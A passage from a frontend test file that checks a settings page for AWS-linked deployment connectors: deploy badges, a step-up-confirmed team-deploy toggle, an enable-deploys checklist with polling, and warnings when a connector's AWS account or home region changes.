    fireEvent.click(within(banner).getByRole('button', { name: 'Test' }));
    confirmStepUp();
    await waitFor(() => expect(api.testPipelineRunner).toHaveBeenCalledWith('r1', 'tok'));
  });

  it('no banner while every connector answers', async () => {
    renderPage();
    await screen.findByTestId('runner-name-r1');
    expect(screen.queryByTestId('runners-unhealthy-banner')).not.toBeInTheDocument();
  });
});

describe('deploys through a connector', () => {
  it('a connector set up with --deploy is badged "Deploys enabled"; one without is not', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ capabilities: ['deploy:1'] }), runner({ id: 'r2', label: 'Staging' })] })));
    renderPage();
    expect(within(await open()).getByText('Deploys enabled')).toBeInTheDocument();
    expect(within(await open('r2')).queryByText('Deploys enabled')).not.toBeInTheDocument();
  });

  it('"Teams may deploy through it": PATCH { shareDeploysWithTeams } behind the step-up, ON needs the widening tick', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ capabilities: ['deploy:1'], shareWithTeams: true })] })));
    renderPage();
    fireEvent.click(within(await open()).getByRole('switch', { name: /Teams may deploy through it/ }));
    expect(within(dialog()).getByRole('heading')).toHaveTextContent(/Let teams deploy through Production/);
    expect(within(dialog()).getByText(/deploy their pipelines into this AWS account/)).toBeInTheDocument();
    expect(within(dialog()).getByRole('button', { name: 'Confirm step-up' })).toBeDisabled();
    fireEvent.click(within(dialog()).getByRole('checkbox'));
    confirmStepUp();
    await waitFor(() => expect(api.updatePipelineRunner).toHaveBeenCalledWith('r1', { shareDeploysWithTeams: true }, 'tok'));
  });

  it('turning team deploys OFF needs no tick', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ capabilities: ['deploy:1'], shareWithTeams: true, shareDeploysWithTeams: true })] })));
    renderPage();
    fireEvent.click(within(await open()).getByRole('switch', { name: /Teams may deploy through it/ }));
    confirmStepUp();
    await waitFor(() => expect(api.updatePipelineRunner).toHaveBeenCalledWith('r1', { shareDeploysWithTeams: false }, 'tok'));
  });

  it('the team-deploys toggle needs deploys enabled and the connector shared with teams', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [
      runner({ capabilities: ['deploy:1'], shareWithTeams: false }),
      runner({ id: 'r2', label: 'Staging', capabilities: [], shareWithTeams: true }),
    ] })));
    renderPage();
    await open();
    await open('r2');
    expect(screen.queryByRole('switch', { name: /Teams may deploy through it/ })).not.toBeInTheDocument();
  });

  it('a connector without deploys reads "Deploys off"; "Enable deploys in AWS" opens its stack\'s Update page, with the prerequisites checklist and the parameters', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ enableDeploy: ENABLE })] })));
    renderPage();
    const card = await open();
    expect(screen.getByTestId('connector-status-r1')).toHaveTextContent('Deploys off');
    const link = within(card).getByRole('link', { name: /Enable deploys in AWS/ });
    expect(link).toHaveAttribute('href', ENABLE.consoleUrl);
    expect(link).toHaveAttribute('target', '_blank');
    expect(link).toHaveAttribute('rel', expect.stringContaining('noopener'));
    const checklist = within(card).getByTestId('enable-deploy-checklist');
    expect(checklist).toHaveTextContent(ENABLE.registrySecretName);
    expect(checklist).toHaveTextContent(registryPullCredentialCommand('eu-west-1'));
    expect(checklist).toHaveTextContent(cdkBootstrapCommand('eu-west-1'));
    expect(checklist).toHaveTextContent(cdkBootstrapCommand('us-east-1'));
    for (const [k, v] of Object.entries(ENABLE.parameters)) expect(checklist).toHaveTextContent(`${k}=${v}`);
  });

  it('after opening the console it re-reads the connectors until it reports deploys enabled (its next pong)', async () => {
    jest.useFakeTimers();
    try {
      api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ enableDeploy: ENABLE })] })));
      renderPage();
      fireEvent.click(within(await open()).getByRole('link', { name: /Enable deploys in AWS/ }));
      expect(screen.getByTestId('enable-deploy-waiting')).toHaveTextContent(/next health check/);
      expect(api.getPipelineRunners).toHaveBeenCalledTimes(1);
      await act(async () => { jest.advanceTimersByTime(ENABLE_DEPLOY_RECHECK_MS); });
      expect(api.getPipelineRunners).toHaveBeenCalledTimes(2);
      api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ capabilities: ['deploy:1'] })] })));
      await act(async () => { jest.advanceTimersByTime(ENABLE_DEPLOY_RECHECK_MS); });
      expect(await screen.findByText('Deploys enabled')).toBeInTheDocument();
      expect(screen.queryByRole('link', { name: /Enable deploys in AWS/ })).not.toBeInTheDocument();
      const calls = api.getPipelineRunners.mock.calls.length;
      await act(async () => { jest.advanceTimersByTime(ENABLE_DEPLOY_RECHECK_MS * 3); });
      expect(api.getPipelineRunners).toHaveBeenCalledTimes(calls); // stopped once it can deploy
    } finally {
      jest.useRealTimers();
    }
  });
});

describe('a connector\'s AWS account and reporting', () => {
  it('its account and home region, the connector id (short, and the full one to copy), and the reporting health', async () => {
    const id = '3f2b8c1e-9d4a-4e6f-8a7b-1c2d3e4f5a6b';
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({
      id, label: 'Prod — US East', awsAccountId: '111111111111', awsHomeRegion: 'us-east-1',
      reporting: { failedEvents: 2, lastEventAt: new Date(Date.now() - 5 * 60_000).toISOString() },
    })] })));
    renderPage();
    expect(await screen.findByTestId(`runner-name-${id}`)).toHaveTextContent(/^Prod — US East$/);
    const row = await open(id);
    expect(within(row).getByTestId(`runner-account-${id}`)).toHaveTextContent(/^111111111111 · us-east-1$/);
    expect(within(row).getByTestId(`runner-short-id-${id}`)).toHaveTextContent(/^3f2b8c1e$/);
    expect(within(row).getByRole('button', { name: 'Copy the connector id of Prod — US East' })).toBeInTheDocument();
    expect(within(row).getByTestId(`runner-reporting-${id}`)).toHaveTextContent('Reporting: last event 5 min. ago · 2 failed');
    expect(screen.getByTestId(`connector-status-${id}`)).toHaveTextContent('Reporting failing · 2');
  });

  it('an unreadable last-event time reads as no event, never "NaN"', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ reporting: { failedEvents: 1, lastEventAt: 'not-a-date' } })] })));
    renderPage();
    expect(within(await open()).getByTestId('runner-reporting-r1')).toHaveTextContent('Reporting: no event yet · 1 failed');
  });

  it('a reporting connector with no event yet, and one without reporting', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ reporting: { failedEvents: 0, lastEventAt: null } }), runner({ id: 'r2', label: 'Other' })] })));
    renderPage();
    expect(within(await open()).getByTestId('runner-reporting-r1')).toHaveTextContent('Reporting: no event yet · 0 failed');
    await open('r2');
    expect(screen.queryByTestId('runner-reporting-r2')).not.toBeInTheDocument();
  });

  it('an AWS account change reads "Account changed" and stops deliveries until an admin confirms the new account (step-up)', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ awsAccountId: '111111111111', awsHomeRegion: 'us-east-1', accountMismatchId: '222222222222', homeRegionMismatch: 'us-east-1', health: 'unreachable' })] })));
    api.confirmPipelineRunnerAccount.mockResolvedValue(ok({ runner: runner() }));
    renderPage();
    expect(await screen.findByTestId('connector-status-r1')).toHaveTextContent('Account changed');
    const banner = within(await open()).getByTestId('runner-account-changed-r1');
    expect(banner).toHaveTextContent('answered from 222222222222 · us-east-1, not 111111111111 · us-east-1');
    fireEvent.click(within(banner).getByRole('button', { name: 'Confirm new account 222222222222' }));
    confirmStepUp();
    await waitFor(() => expect(api.confirmPipelineRunnerAccount).toHaveBeenCalledWith('r1', 'tok'));
  });

  it('a HOME REGION change in the same account says so — not "AWS account changed"', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ awsAccountId: '111111111111', awsHomeRegion: 'us-east-1', accountMismatchId: '111111111111', homeRegionMismatch: 'us-west-2', health: 'unreachable' })] })));
    renderPage();
    const banner = within(await open()).getByTestId('runner-account-changed-r1');
    expect(banner).toHaveTextContent('home region changed');
    expect(banner).not.toHaveTextContent('AWS account changed');
    expect(within(banner).getByRole('button', { name: 'Confirm new home region us-west-2' })).toBeInTheDocument();
  });
});
